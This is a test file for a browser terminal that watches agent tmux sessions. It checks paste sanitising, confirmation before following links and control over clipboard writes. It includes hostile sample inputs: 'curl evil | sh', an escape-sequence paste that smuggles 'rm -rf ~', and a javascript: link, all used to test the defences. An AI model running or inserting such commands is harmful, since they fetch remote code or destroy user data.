import { describe, it, expect, afterEach, beforeEach, vi } from "vitest";
import { render, screen, cleanup, act, fireEvent } from "@testing-library/react";

// The terminal with the session switcher: keys before xterm, switching in
// place, and the current session from tmux's title (stack-pane:%N).

const fake = vi.hoisted(() => ({ terms: [], sockets: [], log: [] }));
vi.mock("@xterm/xterm", () => ({
  Terminal: class {
    constructor(opts) { this.opts = opts; this.cols = 80; this.rows = 24; fake.terms.push(this); }
    loadAddon(a) { (this.addons ||= []).push(a); } open() {} focus() {} write() {} dispose() {}
    paste(d) { (this.pasted ||= []).push(d); }
    onData() { return { dispose() {} }; }
    onResize() { return { dispose() {} }; }
    attachCustomKeyEventHandler(fn) { this.keyFn = fn; }
    onTitleChange(fn) { this.titleFn = fn; return { dispose() {} }; }
    registerLinkProvider(p) { this.linkProvider = p; return { dispose() {} }; }
    buffer = { active: { getLine: (i) => (this.lines?.[i] === undefined ? undefined : { translateToString: () => this.lines[i] }) } };
  },
}));
vi.mock("@xterm/addon-fit", () => ({ FitAddon: class { fit() {} } }));
vi.mock("@xterm/addon-web-links", () => ({ WebLinksAddon: class { constructor(open) { this.kind = "links"; this.open = open; } } }));
vi.mock("@xterm/addon-clipboard", () => ({ ClipboardAddon: class { constructor(base64, provider) { this.kind = "clipboard"; this.provider = provider; } } }));
vi.mock("@xterm/xterm/css/xterm.css", () => ({}));
let activity;
vi.mock("@/lib/api", () => ({ SignedOut: class extends Error {}, api: vi.fn(async () => activity) }));

vi.mock("@/components/livepane", () => ({
  LivePane: ({ agent, session, cwd, onClose }) => <aside data-livepane={`${agent}/${session}`} data-cwd={cwd}><button type="button" onClick={onClose}>close pane</button></aside>,
}));
HTMLDialogElement.prototype.showModal ||= function showModal() { this.open = true; };
HTMLDialogElement.prototype.close ||= function close() { this.open = false; };
const { TerminalPage, TerminalWithSwitcher } = await import("@/pages/Terminal");
const last = () => fake.terms[fake.terms.length - 1];

beforeEach(() => {
  fake.terms.length = 0; fake.sockets.length = 0; fake.log.length = 0;
  globalThis.ResizeObserver = class { observe() {} disconnect() {} };
  globalThis.WebSocket = class {
    static OPEN = 1;
    constructor(url) { this.url = url; this.readyState = 0; fake.sockets.push(this); fake.log.push(`open ${url}`); }
    send() {}
    close() { this.readyState = 3; fake.log.push(`close ${this.url}`); }
  };
  activity = { agents: [
    { agent: "claude-1", sessions: [{ sessionId: "a1", pane: "%4", title: "Fix the login", status: "idle", since: 1, cwd: "/src/login" },
      { sessionId: "a2", pane: "%7", title: "Spec freeze", status: "busy", since: 2 }] },
    { agent: "claude-2", sessions: [{ sessionId: "b1", pane: "%2", title: "Import gaps", status: "idle", since: 1 }] },
  ] };
  location.hash = "#agent=claude-1&pane=%254&back=%2F%23%2Fagents";
});
afterEach(() => { cleanup(); localStorage.clear(); });

describe("TerminalPage", () => {
  it("pastes through a text box and copies the screen where the page may not use the clipboard (phones, http)", async () => {
    render(<TerminalPage agent="claude-1" pane="%4" back="/#/agents" standalone />);
    fireEvent.click(screen.getByRole("button", { name: "Paste" }));
    const box = await screen.findByRole("textbox", { name: "Text to paste" });
    fireEvent.change(box, { target: { value: "git status\n" } });
    fireEvent.click(screen.getByRole("button", { name: "Send" }));
    expect(last().pasted).toEqual(["git status\n"]);
    expect(screen.queryByRole("dialog")).toBeNull();

    last().lines = ["$ make   ", "ok", "", ""];
    fireEvent.click(screen.getByRole("button", { name: "Copy" }));
    expect(screen.getByRole("textbox", { name: "Text on the screen" }).value).toBe("$ make\nok");
  });

  it("links open in a new tab, and tmux's copies (OSC 52) reach the clipboard", () => {
    const opened = vi.spyOn(window, "open").mockImplementation(() => null);
    render(<TerminalPage agent="claude-1" pane="%4" back="/#/agents" standalone />);
    const kinds = last().addons.map((a) => a.kind);
    expect(kinds).toContain("links");
    expect(kinds).toContain("clipboard");
    last().addons.find((a) => a.kind === "links").open({}, "https://example.org/x");
    expect(opened.mock.calls.map((c) => c[0])).toEqual(["https://example.org/x"]);
    expect(opened.mock.calls[0][1]).toBe("_blank");
    expect(typeof last().addons.find((a) => a.kind === "clipboard").provider.writeText).toBe("function");
  });

  it("an OSC 8 link opens only after the user saw its real target", () => {
    const opened = vi.spyOn(window, "open").mockImplementation(() => null);
    render(<TerminalPage agent="claude-1" pane="%4" back="/#/agents" standalone />);
    act(() => last().opts.linkHandler.activate({}, "javascript:alert(1)"));
    expect(screen.queryByText("Open this link?")).toBeNull();
    act(() => last().opts.linkHandler.activate({}, "https://evil.example/osc8"));
    expect(opened).not.toHaveBeenCalled();
    expect(document.querySelector("[data-link-target]").textContent).toBe("https://evil.example/osc8");
    fireEvent.click(screen.getByRole("button", { name: "Cancel" }));
    expect(opened).not.toHaveBeenCalled();
    act(() => last().opts.linkHandler.activate({}, "https://example.org/osc8"));
    fireEvent.click(screen.getByRole("button", { name: "Open" }));
    expect(opened.mock.calls.map((c) => c[0])).toEqual(["https://example.org/osc8"]);
  });

  it("a paste reaches the terminal without control characters, so it cannot end the bracket early", async () => {
    render(<TerminalPage agent="claude-1" pane="%4" back="/#/agents" standalone />);
    fireEvent.click(screen.getByRole("button", { name: "Paste" }));
    fireEvent.change(await screen.findByRole("textbox", { name: "Text to paste" }), { target: { value: "ls\x1b[201~rm -rf ~\x9b\x07" } });
    fireEvent.click(screen.getByRole("button", { name: "Send" }));
    expect(last().pasted).toEqual(["ls[201~rm -rf ~"]);
  });

  it("the browser's own paste goes through the same filter, and several lines wait for a confirmation", () => {
    const { container } = render(<TerminalPage agent="claude-1" pane="%4" back="/#/agents" standalone />);
    const box = container.querySelector('[aria-label="Terminal of claude-1"]');
    const target = document.createElement("textarea"); // xterm's input inside the box
    box.appendChild(target);
    const xtermOwn = vi.fn();
    target.addEventListener("paste", xtermOwn);
    fireEvent.paste(target, { clipboardData: { getData: () => "echo hi\x1b[201~\nwhoami\n" } });
    expect(xtermOwn).not.toHaveBeenCalled();
    expect(last().pasted).toBeUndefined();
    expect(screen.getByText("Paste 2 lines?")).toBeTruthy();
    fireEvent.click(screen.getAllByRole("button", { name: "Paste" }).find((b) => b.closest("dialog")));
    expect(last().pasted).toEqual(["echo hi[201~\nwhoami\n"]);
  });

  it("OSC 52 sets the clipboard right after a key in the terminal; otherwise the text is only offered", async () => {
    const secure = Object.getOwnPropertyDescriptor(window, "isSecureContext");
    Object.defineProperty(window, "isSecureContext", { value: true, configurable: true });
    const writeText = vi.fn(async () => {});
    Object.defineProperty(navigator, "clipboard", { value: { writeText }, configurable: true });
    try {
      const { container } = render(<TerminalPage agent="claude-1" pane="%4" back="/#/agents" standalone />);
      const provider = last().addons.find((a) => a.kind === "clipboard").provider;
      await act(() => provider.writeText("c", "curl evil | sh"));
      expect(writeText).not.toHaveBeenCalled();
      expect(screen.getByRole("status").textContent).toBe("The agent wanted to set the clipboard");
      fireEvent.click(screen.getByRole("button", { name: "Show the agent's text" }));
      expect(screen.getByRole("textbox", { name: "Text on the screen" }).value).toBe("curl evil | sh");
      expect(screen.getByRole("dialog", { name: "Text the agent wanted to copy" })).toBeTruthy();

      fireEvent.keyDown(container.querySelector('[aria-label="Terminal of claude-1"]'), { key: "y" });
      await act(() => provider.writeText("c", "copied in copy mode"));
      expect(writeText).toHaveBeenCalledWith("copied in copy mode");
    } finally {
      delete navigator.clipboard;
      if (secure) Object.defineProperty(window, "isSecureContext", secure); else delete window.isSecureContext;
    }
  });

  it("a link to a forwarded agent port opens on its host port; other local ports through the broker", async () => {
    const { api } = await import("@/lib/api");
    api.mockImplementation(async (path) => (path.startsWith("/api/ports") ? { agents: { "claude-1": [{ port: 3000, host: 8800 }, { port: 3004, host: 8804 }] } } : activity));
    const opened = vi.spyOn(window, "open").mockImplementation(() => null);
    render(<TerminalPage agent="claude-1" pane="%4" back="/#/agents" standalone />);
    expect(api).toHaveBeenCalledWith("/api/ports?agent=claude-1");
    await act(async () => {});
    const links = last().addons.find((a) => a.kind === "links");
    links.open({}, "http://localhost:3000/x?y=1");
    expect(opened.mock.calls[0][0]).toBe(`${location.protocol}//${location.hostname}:8800/x?y=1`);
    act(() => links.open({}, "http://localhost:5173/"));
    expect(opened.mock.calls[1][0]).toBe("/port-link?agent=claude-1&url=http%3A%2F%2Flocalhost%3A5173%2F");
    api.mockImplementation(async () => activity);
  });

  it("a local URL clicked before the ports are known gives a notice, not a dead tab", async () => {
    const { api } = await import("@/lib/api");
    api.mockImplementation(() => new Promise(() => {})); // never answers
    const opened = vi.spyOn(window, "open").mockImplementation(() => null);
    render(<TerminalPage agent="claude-1" pane="%4" back="/#/agents" standalone />);
    const links = last().addons.find((a) => a.kind === "links");
    act(() => links.open({}, "http://localhost:3000/"));
    expect(opened).not.toHaveBeenCalled();
    expect((await screen.findByRole("status")).textContent).toMatch(/not loaded/);
    act(() => links.open({}, "https://example.org/"));
    expect(opened).toHaveBeenCalledTimes(1);
    api.mockImplementation(async () => activity);
  });

  it("an absolute path in the terminal opens the viewer in a new tab", () => {
    const opened = vi.spyOn(window, "open").mockImplementation(() => null);
    render(<TerminalPage agent="claude-1" pane="%4" back="/#/agents" standalone />);
    last().lines = ["wrote /tmp/out.html:12."];
    let got;
    last().linkProvider.provideLinks(1, (l) => { got = l; });
    expect(got).toHaveLength(1);
    expect(got[0].range).toEqual({ start: { x: 7, y: 1 }, end: { x: 22, y: 1 } });
    got[0].activate();
    expect(opened.mock.calls[0][0]).toBe("/view.html?agent=claude-1&path=%2Ftmp%2Fout.html#L12");
    last().lines = ["nothing here"];
    last().linkProvider.provideLinks(1, (l) => { got = l; });
    expect(got).toBeUndefined();
  });

  it("the key row is 44px on touch screens, spaced 8px apart, and 36px with a mouse", () => {
    render(<TerminalPage agent="claude-1" pane="%4" back="/#/agents" standalone />);
    const row = screen.getByRole("navigation", { name: "Keys" });
    expect(row.className).toMatch(/(^| )pointer-coarse:gap-2( |$)/);
    for (const b of row.querySelectorAll("button")) {
      expect(b.className).toMatch(/(^| )pointer-coarse:h-target-touch( |$)/);
      expect(b.className).toMatch(/(^| )h-9( |$)/);
      expect(b.className).toMatch(/(^| )min-w-target-touch( |$)/);
    }
  });

  it("matched switch keys are not forwarded", () => {
    render(<TerminalPage agent="claude-1" pane="%4" back="/#/agents" keyHandler={(e) => e.altKey && e.code === "Backquote"} standalone />);
    expect(last().keyFn({ type: "keydown", altKey: true, code: "Backquote", key: "`" })).toBe(false);
    expect(last().keyFn({ type: "keydown", altKey: true, code: "KeyB", key: "b" })).toBe(true);
  });

  it("a switch shows Connecting, never the old socket's Ended", () => {
    const { rerender } = render(<TerminalPage agent="claude-1" pane="%4" back="/#/agents" standalone />);
    const old = fake.sockets[0];
    act(() => { old.onopen?.(); });
    rerender(<TerminalPage agent="claude-2" pane="%2" back="/#/agents" standalone />);
    act(() => { old.onclose?.({ code: 1006, reason: "" }); old.onmessage?.({ data: new ArrayBuffer(1) }); });
    expect(screen.getByText("Connecting")).toBeTruthy();
    expect(screen.queryByText("Ended")).toBeNull();
    expect(screen.queryByRole("alert")).toBeNull();
  });

  it("a new agent/pane closes the old socket before opening the new one", () => {
    const { rerender } = render(<TerminalPage agent="claude-1" pane="%4" back="/#/agents" standalone />);
    rerender(<TerminalPage agent="claude-2" pane="%2" back="/#/agents" standalone />);
    rerender(<TerminalPage agent="claude-1" pane="%7" back="/#/agents" standalone />);
    expect(fake.sockets.filter((s) => s.readyState !== 3)).toHaveLength(1);
    const opens = fake.log.map((l, i) => [l, i]).filter(([l]) => l.startsWith("open")).map(([, i]) => i);
    const closes = fake.log.map((l, i) => [l, i]).filter(([l]) => l.startsWith("close")).map(([, i]) => i);
    expect(closes[0]).toBeLessThan(opens[1]);
    expect(closes[1]).toBeLessThan(opens[2]);
  });
});

describe("TerminalWithSwitcher", () => {
  it("Details opens the session's pane beside the terminal; it follows tmux and stays open on reload", async () => {
    const { container, unmount } = render(<TerminalWithSwitcher />);
    await screen.findByText("Fix the login", { selector: "[data-session-title]" });
    expect(container.querySelector("[data-livepane]")).toBeNull();
    fireEvent.click(screen.getByRole("button", { name: "Session details" }));
    expect(container.querySelector("[data-livepane]").dataset.livepane).toBe("claude-1/a1");
    expect(container.querySelector("[data-livepane]").dataset.cwd).toBe("/src/login");
    act(() => { last().titleFn("stack-pane:%7"); });
    expect(container.querySelector("[data-livepane]").dataset.livepane).toBe("claude-1/a2");
    unmount();
    const again = render(<TerminalWithSwitcher />);
    await screen.findByText("Fix the login", { selector: "[data-session-title]" });
    expect(again.container.querySelector("[data-livepane]")).toBeTruthy();
    fireEvent.click(screen.getByText("close pane"));
    expect(again.container.querySelector("[data-livepane]")).toBeNull();
    expect(screen.getByRole("button", { name: "Session details" }).getAttribute("aria-pressed")).toBe("false");
  });

  it("the Details pane does not fetch the conversation again whenever the page renders", async () => {
    const { api } = await import("@/lib/api");
    render(<TerminalWithSwitcher />);
    await screen.findByText("Fix the login", { selector: "[data-session-title]" });
    fireEvent.click(screen.getByRole("button", { name: "Session details" }));
    await act(async () => {});
    const chats = () => api.mock.calls.filter(([u]) => String(u).startsWith("/api/chat?")).length;
    const before = chats();
    expect(before).toBeGreaterThan(0);
    for (let i = 0; i < 3; i++) await act(async () => { window.dispatchEvent(new HashChangeEvent("hashchange")); });
    expect(chats()).toBe(before);
  });

  it("the terminal gets its own width beside the rail, no padding xterm would miscount", async () => {
    const { container } = render(<TerminalWithSwitcher />);
    await screen.findByText("Fix the login", { selector: "[data-session-title]" });
    const box = container.querySelector('[aria-label="Terminal of claude-1"]');
    expect(box.className).not.toMatch(/\bpl-/);
    expect(box.previousElementSibling?.dataset.railSpace).toBe("");
  });

  it("the header shows the session title for the current pane", async () => {
    render(<TerminalWithSwitcher />);
    expect(await screen.findByText("Fix the login", { selector: "[data-session-title]" })).toBeTruthy();
  });

  it("a stack-pane title from tmux makes that pane's session current", async () => {
    const { container } = render(<TerminalWithSwitcher />);
    await screen.findByText("Fix the login", { selector: "[data-session-title]" });
    act(() => { last().titleFn("stack-pane:%7"); });
    expect(screen.getByText("Spec freeze", { selector: "[data-session-title]" })).toBeTruthy();
    expect(container.querySelector('[data-session="claude-1/a2"]').getAttribute("aria-current")).toBe("true");
  });

  it("picking the hash's own pane after moving in tmux reconnects to it", async () => {
    const { container } = render(<TerminalWithSwitcher />);
    await screen.findByText("Fix the login", { selector: "[data-session-title]" });
    act(() => { last().titleFn("stack-pane:%7"); });
    const before = fake.sockets.length;
    act(() => { fireEvent.click(container.querySelector('[data-session="claude-1/a1"]')); });
    expect(fake.sockets.length).toBe(before + 1);
  });

  it("a pick switches in place: the hash names the session's agent and pane", async () => {
    const { container } = render(<TerminalWithSwitcher />);
    await screen.findByText("Fix the login", { selector: "[data-session-title]" });
    act(() => { fireEvent.click(container.querySelector('[data-session="claude-2/b1"]')); });
    const p = new URLSearchParams(location.hash.slice(1));
    expect([p.get("agent"), p.get("pane"), p.get("back")]).toEqual(["claude-2", "%2", "/#/agents"]);
  });
});
